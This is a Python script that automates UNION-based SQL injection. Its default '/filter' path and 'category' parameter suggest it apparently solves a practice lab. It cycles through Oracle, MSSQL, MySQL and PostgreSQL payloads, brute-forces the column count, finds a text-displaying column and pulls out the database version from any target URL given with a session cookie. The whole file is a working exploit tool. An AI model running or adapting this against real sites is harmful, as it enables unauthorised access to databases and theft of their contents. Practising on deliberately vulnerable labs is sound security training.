#!/usr/bin/env python3
import argparse
import re
import sys

from lib.client import Target
from lib.dialects import BY_NAME, MSSQL, MYSQL, ORACLE, POSTGRES, Dialect

CANDIDATES = [ORACLE, MSSQL, MYSQL, POSTGRES]
MAX_COLUMNS = 10
MARKER = "qZvq9"
PAIR_RE = re.compile(re.escape(MARKER) + "(.*?)" + re.escape(MARKER), re.S)


def union_payload(dia: Dialect, cols: list[str]) -> str:
    select = "UNION SELECT " + ",".join(cols) + dia.from_dual
    return f"' {select}{dia.comment}"


def ask(target: Target, path: str, param: str, payload: str):
    return target.get(path, params={param: payload})


def extract(text: str) -> str | None:
    for c in PAIR_RE.findall(text):
        if "'" not in c and "&" not in c:
            return c.strip()
    return None


def find_columns(target: Target, path: str, param: str, dia: Dialect) -> int | None:
    for n in range(1, MAX_COLUMNS + 1):
        resp = ask(target, path, param, union_payload(dia, ["NULL"] * n))
        if resp.status_code == 200:
            return n
    return None


def read_version(target: Target, path: str, param: str, dia: Dialect, ncols: int):
    for i in range(ncols):
        cols = ["NULL"] * ncols
        cols[i] = dia.concat(f"'{MARKER}'", dia.version, f"'{MARKER}'")
        resp = ask(target, path, param, union_payload(dia, cols))
        version = extract(resp.text)
        if version:
            return i, version
    return None


def solve_with(target: Target, path: str, param: str, dia: Dialect):
    if dia.version is None:
        return None
    ncols = find_columns(target, path, param, dia)
    if ncols is None:
        return None
    hit = read_version(target, path, param, dia, ncols)
    if hit is None:
        return None
    text_col, version = hit
    return ncols, text_col, version


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("url")
    ap.add_argument("--session")
    ap.add_argument("--path", default="/filter")
    ap.add_argument("--param", default="category")
    ap.add_argument("--dialect", choices=sorted(BY_NAME))
    args = ap.parse_args()

    candidates = [BY_NAME[args.dialect]] if args.dialect else CANDIDATES

    with Target.from_url(args.url, session=args.session) as target:
        for dia in candidates:
            result = solve_with(target, args.path, args.param, dia)
            if result is None:
                continue
            ncols, text_col, version = result
            print("dialect:", dia.name)
            print("columns:", ncols)
            print("text column:", text_col + 1)
            print("version:", version)
            return

    sys.exit("no dialect produced a working UNION; check injection point / --path / --param")


if __name__ == "__main__":
    main()
